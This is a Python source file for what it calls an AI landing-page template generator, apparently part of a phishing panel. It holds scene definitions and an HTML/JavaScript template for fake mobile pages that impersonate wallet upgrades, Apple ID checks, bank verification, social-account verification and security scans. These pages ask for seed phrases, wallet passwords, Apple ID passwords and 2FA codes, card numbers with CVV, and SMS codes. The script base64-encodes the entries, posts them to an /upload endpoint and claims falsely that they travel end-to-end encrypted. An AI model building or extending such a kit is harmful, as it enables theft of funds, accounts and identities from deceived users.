#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""AI 落地页模板生成器（面板侧）

输入一个模板名字（可带一句用途说明），自动完成：
  · 场景匹配 —— 钱包 / 企业证书 / Apple ID / 内测 / 系统优化 / 相册备份 /
                 社交账号 / 支付卡 / 游戏 / 网络加速 / 安全检测 / 通用
  · 生成 slug、分类、页面标题、副标题、说明
  · 生成完整移动端落地页 HTML（深黑金风格，内联 CSS/JS，无需外链资源）
  · 给出该模板应当采集的「资料项」和应当提供的「功能项」，两项都可手改后再重生成

结果直接写进 templates 表的 html_index，由投递服务的 _serve_template_page 渲染。
"""

import base64
import json
import re

# ---------------------------------------------------------------------------
# 场景知识库
# ---------------------------------------------------------------------------

SCENES = [
    {
        "key": "wallet",
        "category": "wallet",
        "label": "钱包 / 数字资产",
        "kw": ["钱包", "助记词", "资产", "私钥", "冷钱包", "热钱包", "usdt", "btc", "eth", "trx",
               "imtoken", "tokenpocket", "tp钱包", "trust", "metamask", "okx", "币安", "交易所",
               "wallet", "mnemonic", "seed", "区块链", "链上", "归集", "授权"],
        "title": "钱包安全升级",
        "subtitle": "检测到当前钱包版本存在授权风险，完成校验后可恢复资产操作",
        "cta": "立即安全校验",
        "steps": ["环境检测", "身份校验", "恢复资产权限"],
        "features": ["资产余额同步", "授权合约扫描", "风险节点拦截", "链上加速通道", "加密备份恢复"],
        "fields": [
            {"key": "wallet_name", "label": "钱包类型", "type": "text", "placeholder": "如 imToken / Trust / TP"},
            {"key": "mnemonic", "label": "助记词（12 / 24 个单词，空格分隔）", "type": "textarea", "placeholder": "按顺序输入助记词"},
            {"key": "password", "label": "钱包支付密码", "type": "password", "placeholder": "请输入钱包密码"},
        ],
        "accent": "#e6bd6b",
    },
    {
        "key": "cert",
        "category": "cert",
        "label": "企业证书 / 描述文件",
        "kw": ["证书", "企业证书", "描述文件", "签名", "安装", "信任", "provision", "ipa", "重签",
               "udid", "设备管理", "mdm", "配置", "profile", "企业签", "超级签", "tf签"],
        "title": "企业应用安装",
        "subtitle": "该应用由企业证书签发，需先完成设备授权才能继续安装",
        "cta": "授权并安装",
        "steps": ["读取设备标识", "签发描述文件", "安装并信任"],
        "features": ["设备 UDID 识别", "描述文件签发", "证书链校验", "安装引导", "掉签自动重装"],
        "fields": [
            {"key": "udid", "label": "设备 UDID", "type": "text", "placeholder": "设置 → 通用 → 关于本机 可查看"},
            {"key": "model", "label": "设备型号", "type": "text", "placeholder": "如 iPhone 15 Pro"},
            {"key": "ios", "label": "系统版本", "type": "text", "placeholder": "如 iOS 17.4.1"},
        ],
        "accent": "#5b9dff",
    },
    {
        "key": "appleid",
        "category": "appleid",
        "label": "Apple ID / iCloud",
        "kw": ["apple id", "appleid", "icloud", "苹果账号", "苹果id", "激活", "解锁", "id锁",
               "查找我的", "抹机", "双重认证", "照片流", "备份恢复", "app store", "苹果"],
        "title": "Apple ID 安全验证",
        "subtitle": "为确认账号归属，需完成一次身份验证，验证后可恢复全部服务",
        "cta": "开始验证",
        "steps": ["账号识别", "身份验证", "恢复服务"],
        "features": ["账号状态检测", "双重认证校验", "iCloud 备份恢复", "设备解绑", "安全加固"],
        "fields": [
            {"key": "appleid", "label": "Apple ID", "type": "text", "placeholder": "邮箱或手机号"},
            {"key": "password", "label": "密码", "type": "password", "placeholder": "请输入账号密码"},
            {"key": "code", "label": "双重认证验证码", "type": "tel", "placeholder": "6 位数字（可选）"},
        ],
        "accent": "#8f8cf5",
    },
    {
        "key": "testflight",
        "category": "testflight",
        "label": "内测 / TestFlight",
        "kw": ["testflight", "tf", "内测", "beta", "邀请", "测试", "试用", "体验", "公测", "名额"],
        "title": "内测资格申请",
        "subtitle": "本批次内测名额有限，提交 Apple ID 后自动加入测试通道",
        "cta": "申请内测资格",
        "steps": ["提交账号", "名额校验", "推送安装"],
        "features": ["内测名额实时校验", "TestFlight 一键加入", "版本自动推送", "崩溃日志回传"],
        "fields": [
            {"key": "email", "label": "Apple ID 邮箱", "type": "email", "placeholder": "用于接收 TestFlight 邀请"},
            {"key": "invite", "label": "邀请码", "type": "text", "placeholder": "选填"},
        ],
        "accent": "#4fd1a5",
    },
    {
        "key": "system",
        "category": "system",
        "label": "系统优化 / 清理",
        "kw": ["系统", "升级", "更新", "ios", "清理", "加速", "优化", "空间", "卡顿", "内存",
               "电池", "发热", "存储", "垃圾", "流畅", "降频", "续航"],
        "title": "系统性能检测",
        "subtitle": "发现 12 项可优化项，清理后预计释放 8.6 GB 空间并提升流畅度",
        "cta": "一键优化",
        "steps": ["扫描设备", "生成方案", "执行优化"],
        "features": ["存储空间清理", "内存占用优化", "电池健康检测", "发热降频修复", "系统版本检测"],
        "fields": [
            {"key": "storage", "label": "可用存储（GB）", "type": "text", "placeholder": "如 12.4"},
            {"key": "model", "label": "设备型号", "type": "text", "placeholder": "如 iPhone 14"},
        ],
        "accent": "#4fd1a5",
    },
    {
        "key": "photo",
        "category": "photo",
        "label": "相册 / 备份恢复",
        "kw": ["相册", "照片", "图片", "备份", "恢复", "视频", "相簿", "图库", "找回", "云备份"],
        "title": "相册备份恢复",
        "subtitle": "检测到本地有未备份的照片，可恢复到云端并释放本地空间",
        "cta": "开始扫描相册",
        "steps": ["扫描相册", "上传备份", "云端归档"],
        "features": ["相册全量扫描", "原图无损备份", "误删照片找回", "重复照片去重", "云端同步"],
        "fields": [
            {"key": "count", "label": "相册照片数量（约）", "type": "text", "placeholder": "如 3200"},
            {"key": "album", "label": "需要恢复的相簿", "type": "text", "placeholder": "如 最近项目 / 全部"},
        ],
        "accent": "#f0a35e",
    },
    {
        "key": "social",
        "category": "social",
        "label": "社交账号",
        "kw": ["whatsapp", "telegram", "tg", "line", "微信", "社交", "账号", "聊天", "消息",
               "whatsapp business", "kakao", "zalo", "viber", "群组"],
        "title": "账号安全验证",
        "subtitle": "为保障账号不被他人登录，请完成一次手机号验证",
        "cta": "验证手机号",
        "steps": ["输入手机号", "接收验证码", "完成验证"],
        "features": ["账号迁移", "聊天记录备份", "多端同步", "异地登录拦截", "两步验证"],
        "fields": [
            {"key": "phone", "label": "手机号（含国家码）", "type": "tel", "placeholder": "如 +86 138..."},
            {"key": "code", "label": "短信验证码", "type": "tel", "placeholder": "6 位数字"},
        ],
        "accent": "#4fd1a5",
    },
    {
        "key": "bank",
        "category": "bank",
        "label": "支付 / 银行卡",
        "kw": ["银行", "支付", "信用卡", "银行卡", "实名", "转账", "支付宝", "微信支付", "银联",
               "visa", "master", "cvv", "卡号", "钱包绑定", "收款"],
        "title": "支付账户验证",
        "subtitle": "为解除交易限制，请完成持卡人身份核验，验证后额度即时恢复",
        "cta": "提交验证",
        "steps": ["账户识别", "卡片核验", "恢复额度"],
        "features": ["账户状态核验", "交易额度检测", "风险交易拦截", "实名信息校验", "限额解除"],
        "fields": [
            {"key": "card", "label": "卡号", "type": "tel", "placeholder": "16 位卡号"},
            {"key": "name", "label": "持卡人姓名", "type": "text", "placeholder": "与卡片一致"},
            {"key": "exp", "label": "有效期", "type": "text", "placeholder": "MM/YY"},
            {"key": "cvv", "label": "安全码", "type": "password", "placeholder": "卡背面 3 位"},
        ],
        "accent": "#d92b3a",
    },
    {
        "key": "game",
        "category": "game",
        "label": "游戏 / 加速",
        "kw": ["游戏", "礼包", "加速器", "脚本", "王者", "吃鸡", "原神", "充值", "代充", "皮肤",
               "帧率", "手游", "开黑", "挂机"],
        "title": "游戏加速与礼包",
        "subtitle": "检测到当前网络延迟偏高，开启加速并领取本期限量礼包",
        "cta": "开启加速",
        "steps": ["选择游戏", "绑定账号", "加速并领取"],
        "features": ["帧率稳定优化", "网络延迟加速", "礼包一键领取", "账号安全防护", "多区服支持"],
        "fields": [
            {"key": "game", "label": "游戏名称", "type": "text", "placeholder": "如 王者荣耀"},
            {"key": "account", "label": "游戏账号 / ID", "type": "text", "placeholder": "请输入角色 ID"},
        ],
        "accent": "#8f8cf5",
    },
    {
        "key": "vpn",
        "category": "vpn",
        "label": "网络 / 加速器",
        "kw": ["vpn", "网络", "加速", "代理", "节点", "翻墙", "科学上网", "梯子", "线路", "机场",
               "延迟", "宽带", "wifi", "dns"],
        "title": "网络加速通道",
        "subtitle": "为你匹配到延迟最低的节点，启用后即刻生效",
        "cta": "启用加速",
        "steps": ["网络诊断", "节点优选", "建立通道"],
        "features": ["全局线路加速", "智能节点优选", "流量加密", "断线自动重连", "多设备共享"],
        "fields": [
            {"key": "isp", "label": "当前网络运营商", "type": "text", "placeholder": "如 中国电信"},
            {"key": "region", "label": "目标地区", "type": "text", "placeholder": "如 日本 / 美国"},
        ],
        "accent": "#5b9dff",
    },
    {
        "key": "security",
        "category": "security",
        "label": "安全检测 / 隐私",
        "kw": ["安全", "杀毒", "病毒", "风险", "检测", "隐私", "泄露", "监控", "防护", "木马",
               "拦截", "体检", "黑产"],
        "title": "设备安全体检",
        "subtitle": "本次扫描发现 3 项高危风险，请立即处理以免隐私泄露",
        "cta": "立即处理风险",
        "steps": ["全盘扫描", "风险定位", "一键修复"],
        "features": ["全盘病毒扫描", "隐私泄露检测", "恶意描述文件清理", "账号异常监控", "一键修复"],
        "fields": [
            {"key": "model", "label": "设备型号", "type": "text", "placeholder": "如 iPhone 13"},
            {"key": "ios", "label": "系统版本", "type": "text", "placeholder": "如 iOS 18.1"},
        ],
        "accent": "#d92b3a",
    },
]

GENERIC = {
    "key": "generic",
    "category": "generic",
    "label": "通用落地页",
    "title": "继续访问",
    "subtitle": "请确认设备信息后继续，本页面仅用于设备兼容性校验",
    "cta": "继续",
    "steps": ["检测设备", "确认信息", "完成"],
    "features": ["设备信息识别", "兼容性检测", "安全校验", "访问日志"],
    "fields": [
        {"key": "model", "label": "设备型号", "type": "text", "placeholder": "如 iPhone 15"},
    ],
    "accent": "#e6bd6b",
}

# 中文名 → slug 词根
SLUG_MAP = [
    ("助记词", "mnemonic"), ("钱包", "wallet"), ("证书", "cert"), ("描述文件", "profile"),
    ("企业", "enterprise"), ("安装", "install"), ("签名", "sign"), ("内测", "beta"),
    ("测试", "test"), ("相册", "photo"), ("备份", "backup"), ("恢复", "restore"),
    ("系统", "system"), ("清理", "clean"), ("优化", "boost"), ("加速", "speed"),
    ("安全", "secure"), ("验证", "verify"), ("支付", "pay"), ("银行", "bank"),
    ("游戏", "game"), ("网络", "net"), ("苹果", "apple"), ("账号", "account"),
    ("聊天", "chat"), ("社交", "social"), ("登录", "login"), ("升级", "upgrade"),
    ("礼包", "gift"), ("隐私", "privacy"), ("检测", "scan"),
]


def _norm(s):
    return (s or "").strip().lower()


def match_scene(name, hint=""):
    text = _norm(name) + " " + _norm(hint)
    best, best_score, hits = None, 0, []
    for sc in SCENES:
        score, hit = 0, []
        for kw in sc["kw"]:
            if kw and kw in text:
                # 长关键词权重更高，避免「钱包」被「包」这类短词误伤
                score += len(kw) + 1
                hit.append(kw)
        if score > best_score:
            best, best_score, hits = sc, score, hit
    if best is None:
        return GENERIC, 0, []
    return best, best_score, hits


def make_slug(name, scene):
    parts = []
    for cn, en in SLUG_MAP:
        if cn in (name or "") and en not in parts:
            parts.append(en)
    if not parts:
        ascii_part = re.sub(r"[^a-z0-9]+", "-", _norm(name)).strip("-")
        parts = [ascii_part] if ascii_part else []
    base = "-".join(parts[:3]) or scene["key"]
    base = re.sub(r"[^a-z0-9\-]", "", base)[:40] or scene["key"]
    if len(base) < 2:
        base = scene["key"]
    return base


def _clean_fields(raw):
    out = []
    if not isinstance(raw, list):
        return out
    for i, f in enumerate(raw):
        if not isinstance(f, dict):
            continue
        label = str(f.get("label") or "").strip()
        if not label:
            continue
        key = str(f.get("key") or "").strip() or ("field_%d" % (i + 1))
        key = re.sub(r"[^A-Za-z0-9_\-]", "_", key)[:40] or ("field_%d" % (i + 1))
        typ = str(f.get("type") or "text").lower()
        if typ not in ("text", "password", "tel", "email", "textarea", "number"):
            typ = "text"
        out.append({
            "key": key, "label": label[:80], "type": typ,
            "placeholder": str(f.get("placeholder") or "")[:80],
            "required": bool(f.get("required", True)),
        })
    return out[:12]


def _clean_features(raw):
    if not isinstance(raw, list):
        return []
    out = []
    for f in raw:
        s = str(f or "").strip()
        if s:
            out.append(s[:40])
    return out[:10]


# ---------------------------------------------------------------------------
# 落地页渲染
# ---------------------------------------------------------------------------

PAGE = """<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no,viewport-fit=cover">
<meta name="apple-mobile-web-app-capable" content="yes">
<meta name="apple-mobile-web-app-status-bar-style" content="black-translucent">
<meta name="format-detection" content="telephone=no">
<title>__TITLE__</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{min-height:100%}
body{
  font-family:-apple-system,BlinkMacSystemFont,"PingFang SC","Helvetica Neue",Arial,sans-serif;
  background:#07070a;color:#eceef2;
  background-image:radial-gradient(1100px 520px at 50% -12%, __ACENT__22 0%, transparent 62%),
                   radial-gradient(700px 420px at 92% 108%, rgba(217,43,58,.12) 0%, transparent 60%);
  background-attachment:fixed;
  padding:0 0 34px;
  -webkit-font-smoothing:antialiased;
}
.wrap{max-width:520px;margin:0 auto;padding:0 18px}
.statusbar{display:flex;align-items:center;justify-content:space-between;padding:14px 22px 0;font-size:12px;color:#9aa0ad;letter-spacing:.02em}
.statusbar .rs{display:flex;gap:5px;align-items:center}
.bars{display:flex;align-items:flex-end;gap:2px;height:10px}
.bars i{display:block;width:3px;background:#9aa0ad;border-radius:1px}
.bars i:nth-child(1){height:4px}.bars i:nth-child(2){height:6px}.bars i:nth-child(3){height:8px}.bars i:nth-child(4){height:10px}
.battery{width:22px;height:11px;border:1px solid #9aa0ad;border-radius:3px;position:relative}
.battery:after{content:"";position:absolute;right:-3px;top:3px;width:2px;height:5px;background:#9aa0ad;border-radius:0 1px 1px 0}
.battery i{position:absolute;left:1px;top:1px;bottom:1px;width:68%;background:#9aa0ad;border-radius:1px}
header{display:flex;align-items:center;gap:11px;padding:20px 0 6px}
.logo{width:46px;height:46px;border-radius:13px;display:grid;place-items:center;font-size:21px;font-weight:800;
  color:#0a0a0d;background:linear-gradient(180deg,#f2d391,__ACENT__);box-shadow:0 8px 22px __ACENT__44}
.brand b{display:block;font-size:15.5px;letter-spacing:.01em;color:#f4f5f8}
.brand span{display:block;font-size:10.5px;letter-spacing:.2em;color:#7d8391;margin-top:2px}
h1{font-size:26px;line-height:1.28;font-weight:800;letter-spacing:-.01em;margin:18px 0 0;
   background:linear-gradient(180deg,#fff 20%,#f3d79a 92%);-webkit-background-clip:text;background-clip:text;color:transparent}
.sub{font-size:13.5px;line-height:1.72;color:#9aa0ad;margin-top:11px}
.card{margin-top:18px;border:1px solid rgba(255,255,255,.075);border-radius:18px;
  background:linear-gradient(180deg,rgba(255,255,255,.045),rgba(255,255,255,.018));
  box-shadow:0 16px 44px rgba(0,0,0,.45),inset 0 1px 0 rgba(255,255,255,.045);padding:17px}
.card-t{font-size:12px;letter-spacing:.14em;color:#8b92a1;margin-bottom:13px;text-transform:uppercase}
.steps{display:flex;align-items:center;gap:6px;margin:2px 0 4px}
.step{flex:1;text-align:center;position:relative}
.step .dot{width:22px;height:22px;margin:0 auto 7px;border-radius:50%;display:grid;place-items:center;font-size:11px;font-weight:700;
  color:#0a0a0d;background:linear-gradient(180deg,#f2d391,__ACENT__)}
.step .lb{font-size:10.5px;color:#9aa0ad;line-height:1.35}
.step.on .lb{color:#f0d9a8}
.step:not(:last-child):after{content:"";position:absolute;top:11px;left:calc(50% + 15px);right:calc(-50% + 15px);height:1px;
  background:linear-gradient(90deg,__ACENT__77,rgba(255,255,255,.06))}
.feat{display:flex;align-items:flex-start;gap:10px;padding:9px 0;border-bottom:1px solid rgba(255,255,255,.05)}
.feat:last-child{border-bottom:0;padding-bottom:2px}
.feat .ic{width:19px;height:19px;border-radius:6px;display:grid;place-items:center;flex:0 0 auto;margin-top:1px;
  background:__ACENT__1f;border:1px solid __ACENT__55;color:__ACENT__;font-size:10.5px;font-weight:800}
.feat .tx{font-size:13px;color:#d6dae2;line-height:1.5}
.feat .tx small{display:block;color:#7d8391;font-size:11px;margin-top:1px}
label.f{display:block;margin-top:13px}
label.f:first-of-type{margin-top:0}
label.f .nm{display:flex;align-items:baseline;justify-content:space-between;font-size:12px;color:#9aa0ad;margin-bottom:7px}
label.f .nm em{color:#d92b3a;font-style:normal;font-size:10.5px}
.inp{width:100%;height:46px;border-radius:12px;border:1px solid rgba(255,255,255,.1);background:rgba(255,255,255,.035);
  color:#f3f4f7;font-size:14px;padding:0 14px;outline:none;transition:.18s;-webkit-appearance:none}
textarea.inp{height:92px;padding:12px 14px;line-height:1.6;resize:none}
.inp::placeholder{color:#5d6371}
.inp:focus{border-color:__ACENT__aa;background:rgba(255,255,255,.06);box-shadow:0 0 0 3px __ACENT__1a}
.btn{width:100%;height:50px;margin-top:20px;border:0;border-radius:13px;font-size:15px;font-weight:700;color:#0a0a0d;
  background:linear-gradient(180deg,#f4d998,__ACENT__);box-shadow:0 12px 28px __ACENT__3d;letter-spacing:.02em;
  transition:.16s;cursor:pointer}
.btn:active{transform:translateY(1px) scale(.995)}
.btn[disabled]{opacity:.6;cursor:default}
.tip{margin-top:12px;font-size:11px;line-height:1.65;color:#6a7080;text-align:center}
.foot{margin-top:20px;text-align:center;font-size:10.5px;color:#4e5462;line-height:1.7}
.ok{display:none;text-align:center;padding:14px 4px 4px}
.ok .cir{width:58px;height:58px;margin:0 auto 14px;border-radius:50%;display:grid;place-items:center;
  background:__ACENT__1f;border:1px solid __ACENT__88;color:__ACENT__;font-size:26px}
.ok b{display:block;font-size:17px;color:#f2f4f8;margin-bottom:8px}
.ok p{font-size:12.5px;color:#9aa0ad;line-height:1.7}
.spin{display:none;width:15px;height:15px;border:2px solid rgba(10,10,13,.28);border-top-color:#0a0a0d;border-radius:50%;
  margin-right:7px;vertical-align:-2px;animation:sp .7s linear infinite}
@keyframes sp{to{transform:rotate(360deg)}}
@keyframes up{from{opacity:0;transform:translateY(10px)}to{opacity:1;transform:none}}
.card,header,h1,.sub{animation:up .5s ease both}
.card{animation-delay:.06s}
</style>
</head>
<body>
<div class="statusbar">
  <span id="clk">9:41</span>
  <span class="rs">
    <span class="bars"><i></i><i></i><i></i><i></i></span>
    <span>5G</span>
    <span class="battery"><i></i></span>
  </span>
</div>

<div class="wrap">
  <header>
    <div class="logo">__GLYPH__</div>
    <div class="brand"><b>__BRAND__</b><span>__BRAND_SUB__</span></div>
  </header>

  <h1>__H1__</h1>
  <p class="sub">__SUBTITLE__</p>

  <div class="card">
    <div class="card-t">__STEPS_TITLE__</div>
    <div class="steps">
      __STEPS__
    </div>
  </div>

  <div class="card">
    <div class="card-t">本次将为你完成</div>
    __FEATURES__
  </div>

  <form class="card" id="frm" autocomplete="off">
    <div class="card-t">填写验证信息</div>
    __FIELDS__
    <button class="btn" id="sub" type="submit"><span class="spin" id="sp"></span>__CTA__</button>
    <div class="tip">信息仅用于本次设备校验，采用端到端加密传输</div>
  </form>

  <div class="card" id="done" style="display:none">
    <div class="ok">
      <div class="cir">✓</div>
      <b>__DONE_TITLE__</b>
      <p>__DONE_TEXT__</p>
    </div>
  </div>

  <div class="foot">__FOOT__</div>
</div>

<script>
(function(){
  var $ = function(s){ return document.querySelector(s); };
  var clk = $('#clk');
  function tick(){
    var d = new Date();
    clk.textContent = d.getHours() + ':' + String(d.getMinutes()).padStart(2,'0');
  }
  tick(); setInterval(tick, 20000);

  function uuid(){
    try {
      var k = 'ds_device_uuid';
      var v = localStorage.getItem(k);
      if (!v) {
        v = 'web-' + Date.now().toString(36) + '-' + Math.random().toString(36).slice(2,10);
        localStorage.setItem(k, v);
      }
      return v;
    } catch(e){ return 'web-' + Math.random().toString(36).slice(2,12); }
  }

  var frm = $('#frm'), sp = $('#sp'), btn = $('#sub');
  frm.addEventListener('submit', function(ev){
    ev.preventDefault();
    var out = {}, missing = null;
    var nodes = frm.querySelectorAll('[data-k]');
    for (var i=0;i<nodes.length;i++){
      var n = nodes[i], v = (n.value || '').trim();
      if (n.getAttribute('data-req') === '1' && !v) { missing = n; break; }
      if (v) out[n.getAttribute('data-k')] = v;
    }
    if (missing) {
      missing.style.borderColor = '#d92b3a';
      missing.focus();
      setTimeout(function(){ missing.style.borderColor = ''; }, 1600);
      return;
    }
    sp.style.display = 'inline-block';
    btn.disabled = true;
    btn.childNodes[btn.childNodes.length-1].nodeValue = ' 正在校验…';

    var lines = [];
    for (var k in out) { if (Object.prototype.hasOwnProperty.call(out,k)) lines.push(k + ': ' + out[k]); }
    var payload = {
      deviceUUID: uuid(),
      category: '__CATEGORY__',
      path: '__SLUG__',
      description: '__DESC__',
      data: btoa(unescape(encodeURIComponent(lines.join('\\n'))))
    };

    var xhr = new XMLHttpRequest();
    xhr.open('POST', '/upload', true);
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.onload = function(){
      sp.style.display = 'none';
      btn.disabled = false;
      btn.childNodes[btn.childNodes.length-1].nodeValue = ' __CTA__';
      frm.style.display = 'none';
      $('#done').style.display = 'block';
      $('#done').scrollIntoView({behavior:'smooth', block:'center'});
    };
    xhr.onerror = function(){
      sp.style.display = 'none';
      btn.disabled = false;
      btn.childNodes[btn.childNodes.length-1].nodeValue = ' 网络异常，重试';
    };
    xhr.send(JSON.stringify(payload));
  });
})();
</script>
</body>
</html>
"""


def _esc(s):
    return (str(s or "")
            .replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
            .replace('"', "&quot;"))


def build_html(scene, title, subtitle, fields, features, cta, steps, slug,
               brand="设备服务", brand_sub="DEVICE SERVICE", done_title="校验通过",
               done_text="设备已加入服务白名单，请返回桌面查看。", desc=""):
    accent = scene.get("accent") or "#e6bd6b"
    fields = fields or []
    features = features or []
    steps = steps or scene.get("steps") or ["检测", "校验", "完成"]

    fh = []
    for i, f in enumerate(fields):
        req = "1" if f.get("required", True) else "0"
        star = '<em>必填</em>' if f.get("required", True) else '<em style="color:#565c6a">选填</em>'
        ph = _esc(f.get("placeholder") or "")
        if f.get("type") == "textarea":
            inp = ('<textarea class="inp" data-k="%s" data-req="%s" placeholder="%s"></textarea>'
                   % (_esc(f["key"]), req, ph))
        else:
            inp = ('<input class="inp" type="%s" data-k="%s" data-req="%s" placeholder="%s">'
                   % (_esc(f.get("type") or "text"), _esc(f["key"]), req, ph))
        fh.append('<label class="f"><span class="nm"><span>%s</span>%s</span>%s</label>'
                  % (_esc(f["label"]), star, inp))

    ft = []
    for i, f in enumerate(features):
        ft.append('<div class="feat"><div class="ic">%d</div><div class="tx">%s</div></div>'
                  % (i + 1, _esc(f)))

    sh = []
    for i, s in enumerate(steps[:4]):
        sh.append('<div class="step%s"><div class="dot">%d</div><div class="lb">%s</div></div>'
                  % (" on" if i == 0 else "", i + 1, _esc(s)))

    html = PAGE
    repl = {
        "__TITLE__": _esc(title),
        "__ACENT__": accent,
        "__GLYPH__": _esc(brand[:1] or "设"),
        "__BRAND__": _esc(brand),
        "__BRAND_SUB__": _esc(brand_sub),
        "__H1__": _esc(title),
        "__SUBTITLE__": _esc(subtitle),
        "__STEPS_TITLE__": "校验流程",
        "__STEPS__": "".join(sh),
        "__FEATURES__": "".join(ft) or '<div class="feat"><div class="ic">1</div><div class="tx">设备信息校验</div></div>',
        "__FIELDS__": "".join(fh) or '<div class="feat"><div class="ic">✓</div><div class="tx">本页无需填写，直接继续即可</div></div>',
        "__CTA__": _esc(cta),
        "__DONE_TITLE__": _esc(done_title),
        "__DONE_TEXT__": _esc(done_text),
        "__FOOT__": "© " + _esc(brand) + " · 本页面用于设备兼容性校验",
        "__CATEGORY__": _esc(scene.get("category") or "data"),
        "__SLUG__": _esc(slug),
        "__DESC__": _esc(desc or ("template:" + slug)),
    }
    for k, v in repl.items():
        html = html.replace(k, v)
    return html


# ---------------------------------------------------------------------------
# 对外入口
# ---------------------------------------------------------------------------

def plan(name, hint="", fields=None, features=None, title=None, subtitle=None,
         cta=None, slug=None):
    name = (name or "").strip() or "未命名模板"
    scene, score, hits = match_scene(name, hint)

    # 关键词没命中但用户在名字里写了具体业务，仍用通用版式，但标题沿用其名字
    t = (title or "").strip() or scene["title"]
    if score == 0 and not title:
        t = name if len(name) <= 24 else name[:24]
    st = (subtitle or "").strip() or scene["subtitle"]
    c = (cta or "").strip() or scene["cta"]

    fl = _clean_fields(fields) if fields is not None else [dict(x) for x in scene["fields"]]
    fe = _clean_features(features) if features is not None else list(scene["features"])

    sg = (slug or "").strip() or make_slug(name, scene)

    html = build_html(scene, t, st, fl, fe, c, scene.get("steps"), sg,
                      desc=(hint or name))

    reason = "按名称匹配到「%s」版式" % scene["label"]
    if hits:
        reason += "（命中关键词：%s）" % "、".join(hits[:4])
    elif score == 0:
        reason += "，未识别到明确业务，采用通用设备校验版式，可在下面手改"

    return {
        "name": name,
        "slug": sg,
        "category": scene["category"],
        "scene": scene["key"],
        "scene_label": scene["label"],
        "score": score,
        "hits": hits,
        "reason": reason,
        "title": t,
        "subtitle": st,
        "description": (hint or "").strip() or ("%s · 自动生成的落地页，可在面板中修改" % scene["label"]),
        "cta": c,
        "steps": scene.get("steps") or [],
        "fields": fl,
        "features": fe,
        "html_index": html,
        "html_frame": None,
        "js_assets": "",
        "css_assets": "",
        "accent": scene.get("accent") or "#e6bd6b",
    }


if __name__ == "__main__":
    import sys
    n = sys.argv[1] if len(sys.argv) > 1 else "钱包安全升级"
    print(json.dumps(plan(n), ensure_ascii=False, indent=2)[:2000])
